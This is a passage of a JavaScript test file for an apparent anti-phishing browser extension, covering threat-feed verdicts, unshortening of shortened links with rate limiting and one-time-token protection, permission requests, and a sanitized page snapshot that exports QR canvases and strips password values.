    h.listeners.onMessage[0](
      {
        type: "URL_CHECKER_HOVER_INSPECT",
        href: "https://sub.persisted-feed-phish.xyz/verify",
        visibleText: "Подтвердить аккаунт",
        pageHost: "mail.google.com"
      },
      tabSender,
      resolve
    );
  });
  assert.equal(feedInspect.ok, true);
  assert.equal(feedInspect.result.verdict, "CRITICAL");
  assert.equal(feedInspect.result.shouldShowTooltip, true);
  assert.ok(feedInspect.result.findings.some((f) => f.id === "THREAT_FEED_MATCH"));

  // 3) One-time token link is protected BEFORE rate-limit/network burn or via one_time_blocked
  const oneTimeSender = { id: h.EXT_ID, tab: { id: 92 }, url: "https://mail.google.com/" };
  const oneTimeResp = await new Promise((resolve) => {
    h.listeners.onMessage[0](
      { type: "URL_CHECKER_UNSHORTEN_URL", url: "https://bit.ly/reset?token=secret999" },
      oneTimeSender,
      resolve
    );
  });
  assert.equal(oneTimeResp.ok, true);
  assert.equal(oneTimeResp.mode, "one_time_blocked");
  assert.equal(h.nativeCalls.length, 0);

  // 4) Unshorten succeeds via Deep Engine & enforces 500ms per-tab rate limit
  const unshOk = await new Promise((resolve) => {
    h.listeners.onMessage[0](
      { type: "URL_CHECKER_UNSHORTEN_URL", url: "https://bit.ly/3phish" },
      tabSender,
      resolve
    );
  });
  assert.equal(unshOk.ok, true);
  assert.equal(unshOk.mode, "deep");
  assert.equal(unshOk.data.final_domain, "paypa1-auth.xyz");

  const unshRateLimited = await new Promise((resolve) => {
    h.listeners.onMessage[0](
      { type: "URL_CHECKER_UNSHORTEN_URL", url: "https://bit.ly/3second" },
      tabSender,
      resolve
    );
  });
  assert.equal(unshRateLimited.ok, false);
  assert.equal(unshRateLimited.rate_limited, true);

  // 5) Lite mode fallback opens dashboard.html?url=...&unshorten_hint=1
  const hLite = createBackgroundHarness({
    initialLocal: { hoverGuardEnabled: true },
    failNative: true
  });
  const liteUnsh = await new Promise((resolve) => {
    hLite.listeners.onMessage[0](
      { type: "URL_CHECKER_UNSHORTEN_URL", url: "https://t.co/lite123" },
      { id: hLite.EXT_ID, tab: { id: 93 }, url: "https://web.telegram.org/" },
      resolve
    );
  });
  assert.equal(liteUnsh.ok, true);
  assert.equal(liteUnsh.mode, "lite_fallback");
  assert.equal(hLite.tabsCreated.length, 1);
  assert.match(hLite.tabsCreated[0].url, /dashboard\.html\?url=https%3A%2F%2Ft\.co%2Flite123&unshorten_hint=1/);
});

test("settings_view.js: requestHoverGuardPermissionInGesture calls chrome.permissions.request synchronously in user gesture tick", async () => {
  const { requestHoverGuardPermissionInGesture, HOVER_GUARD_MAIL_ORIGINS, HOVER_GUARD_ALL_ORIGINS } =
    loadSettingsViewModule();

  let calledSynchronously = false;
  let microtaskRanBeforeRequest = false;
  let requestedOrigins = null;

  queueMicrotask(() => {
    microtaskRanBeforeRequest = true;
  });

  const permPromise = requestHoverGuardPermissionInGesture("mail_messengers", {
    request(arg) {
      calledSynchronously = !microtaskRanBeforeRequest;
      requestedOrigins = arg.origins;
      return Promise.resolve(true);
    }
  });

  // Must ALREADY have invoked permissions.request BEFORE awaiting!
  assert.equal(calledSynchronously, true);
  assert.deepEqual(Array.from(requestedOrigins), Array.from(HOVER_GUARD_MAIL_ORIGINS));
  assert.equal(await permPromise, true);

  let allOrigins = null;
  const deniedPromise = requestHoverGuardPermissionInGesture("all", {
    request(arg) {
      allOrigins = arg.origins;
      return Promise.resolve(false);
    }
  });
  assert.deepEqual(Array.from(allOrigins), Array.from(HOVER_GUARD_ALL_ORIGINS));
  assert.equal(await deniedPromise, false);
});

test("content.js: captureSanitizedDomSnapshot exports up to 3 visible square <canvas> as data-uc-qr-png and strips forged attrs", () => {
  const onMessageListeners = [];
  const EXT_ID = "abcdefghijklmnopabcdefghijklmnop";

  function makeMockNode({
    tag = "div",
    attrs = {},
    width = 0,
    height = 0,
    rect = null,
    styleObj = {},
    toDataUrlFn = null,
    children = [],
    textContent = ""
  } = {}) {
    const attrMap = new Map(Object.entries(attrs));
    const node = {
      tagName: tag.toUpperCase(),
      width,
      height,
      textContent,
      children: [...children],
      _styleObj: styleObj,
      _rect: rect,
      _toDataUrlFn: toDataUrlFn,
      getAttribute: (k) => (attrMap.has(k) ? attrMap.get(k) : null),
      setAttribute: (k, v) => attrMap.set(k, String(v)),
      removeAttribute: (k) => attrMap.delete(k),
      hasAttribute: (k) => attrMap.has(k),
      remove() {
        node._removed = true;
      },
      getBoundingClientRect() {
        return node._rect || { width: node.width || 0, height: node.height || 0 };
      },
      toDataURL(mime) {
        if (typeof node._toDataUrlFn === "function") {
          return node._toDataUrlFn(mime);
        }
        return "";
      },
      cloneNode(deep) {
        const clonedChildren = deep ? node.children.map((ch) => ch.cloneNode(true)) : [];
        return makeMockNode({
          tag,
          attrs: Object.fromEntries(attrMap.entries()),
          width: node.width,
          height: node.height,
          rect: node._rect,
          styleObj: node._styleObj,
          toDataUrlFn: null, // cloneNode loses canvas pixel buffer in real browsers!
          children: clonedChildren,
          textContent: node.textContent
        });
      },
      querySelectorAll(selector) {
        const activeChildren = node.children.filter((ch) => !ch._removed);
        const matches = [];
        const matchFn = (el) => {
          const t = el.tagName.toLowerCase();
          if (selector === "canvas") return t === "canvas";
          if (selector === "[data-uc-qr-png]") return el.hasAttribute("data-uc-qr-png");
          if (selector.includes("data-url-checker-widget")) {
            return el.hasAttribute("data-url-checker-widget") || el.hasAttribute("data-url-checker-hover");
          }
          if (selector.includes("input, textarea")) {
            return t === "input" || t === "textarea" || el.hasAttribute("contenteditable");
          }
          return false;
        };
        const walk = (list) => {
          for (const el of list) {
            if (el._removed) continue;
            if (matchFn(el)) matches.push(el);
            if (el.children?.length) walk(el.children);
          }
        };
        walk(activeChildren);
        return matches;
      },
      get outerHTML() {
        const attrsStr = Array.from(attrMap.entries())
          .map(([k, v]) => ` ${k}="${v}"`)
          .join("");
        const inner = node.children
          .filter((ch) => !ch._removed)
          .map((ch) => ch.outerHTML)
          .join("");
        const t = node.tagName.toLowerCase();
        return `<${t}${attrsStr}>${inner}${node.textContent || ""}</${t}>`;
      }
    };
    return node;
  }

  const validPng1 = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAACklEQVR4nGMAAQAABQABDQottAAAAABJRU5ErkJggg==";
  const validPng2 = "data:image/png;base64,QUJDREVGRw==";
  const validPng3 = "data:image/png;base64,MTIzNDU2Nzg=";
  const validPng4 = "data:image/png;base64,U0hPVUxEX0JFX0NBUFBFRF9BVF8z";

  const forgedDiv = makeMockNode({
    tag: "div",
    attrs: { "data-uc-qr-png": "data:image/png;base64,FORGED_BY_PAGE" }
  });
  const hiddenCanvas = makeMockNode({
    tag: "canvas",
    width: 200,
    height: 200,
    styleObj: { display: "none", visibility: "visible", opacity: "1" },
    toDataUrlFn: () => validPng4
  });
  const wideBannerCanvas = makeMockNode({
    tag: "canvas",
    width: 500,
    height: 120,
    styleObj: { display: "block", visibility: "visible", opacity: "1" },
    toDataUrlFn: () => validPng4
  });
  const taintedCanvas = makeMockNode({
    tag: "canvas",
    width: 220,
    height: 220,
    styleObj: { display: "block", visibility: "visible", opacity: "1" },
    toDataUrlFn: () => {
      throw new Error("SecurityError: Tainted canvases may not be exported.");
    }
  });
  const qrCanvas1 = makeMockNode({
    tag: "canvas",
    attrs: { id: "qr1" },
    width: 240,
    height: 240,
    styleObj: { display: "block", visibility: "visible", opacity: "1" },
    toDataUrlFn: () => validPng1
  });
  const qrCanvas2 = makeMockNode({
    tag: "canvas",
    attrs: { id: "qr2" },
    width: 180,
    height: 200,
    styleObj: { display: "block", visibility: "visible", opacity: "1" },
    toDataUrlFn: () => validPng2
  });
  const qrCanvas3 = makeMockNode({
    tag: "canvas",
    attrs: { id: "qr3" },
    width: 300,
    height: 300,
    styleObj: { display: "block", visibility: "visible", opacity: "1" },
    toDataUrlFn: () => validPng3
  });
  const qrCanvas4Extra = makeMockNode({
    tag: "canvas",
    attrs: { id: "qr4" },
    width: 200,
    height: 200,
    styleObj: { display: "block", visibility: "visible", opacity: "1" },
    toDataUrlFn: () => validPng4
  });
  const pwdInput = makeMockNode({
    tag: "input",
    attrs: { type: "password", value: "top_secret_pw" }
  });

  const docRoot = makeMockNode({
    tag: "html",
    children: [
      forgedDiv,
      hiddenCanvas,
      wideBannerCanvas,
      taintedCanvas,
      qrCanvas1,
      qrCanvas2,
      qrCanvas3,
      qrCanvas4Extra,
      pwdInput
    ]
  });

  const win = {
    chrome: {
      runtime: {
        id: EXT_ID,
        sendMessage() {},
        onMessage: { addListener: (fn) => onMessageListeners.push(fn) }
      }
    },
    document: {
      documentElement: docRoot,
      addEventListener() {}
    },
    getComputedStyle: (el) => el._styleObj || { display: "block", visibility: "visible", opacity: "1" },
    setTimeout,
    clearTimeout
  };
  win.window = win;
  win.globalThis = win;

  const ctx = vm.createContext(win);
  const contentCode = fs.readFileSync(path.join(EXT_DIR, "content.js"), "utf8");
  vm.runInContext(contentCode, ctx, { filename: "content.js" });

  let snapshotResp = null;
  onMessageListeners[0](
    { type: "URL_CHECKER_GET_DOM_SNAPSHOT" },
    { id: EXT_ID },
    (resp) => {
      snapshotResp = resp;
    }
  );

  assert.ok(snapshotResp && typeof snapshotResp.html === "string");
  // Forged attribute and password value stripped
  assert.equal(snapshotResp.html.includes("FORGED_BY_PAGE"), false);
  assert.equal(snapshotResp.html.includes("top_secret_pw"), false);
  // First 3 valid visible square canvases exported, 4th capped
  assert.equal(snapshotResp.html.includes(`id="qr1" data-uc-qr-png="${validPng1}"`), true);
  assert.equal(snapshotResp.html.includes(`id="qr2" data-uc-qr-png="${validPng2}"`), true);
  assert.equal(snapshotResp.html.includes(`id="qr3" data-uc-qr-png="${validPng3}"`), true);
  assert.equal(snapshotResp.html.includes(validPng4), false);
});
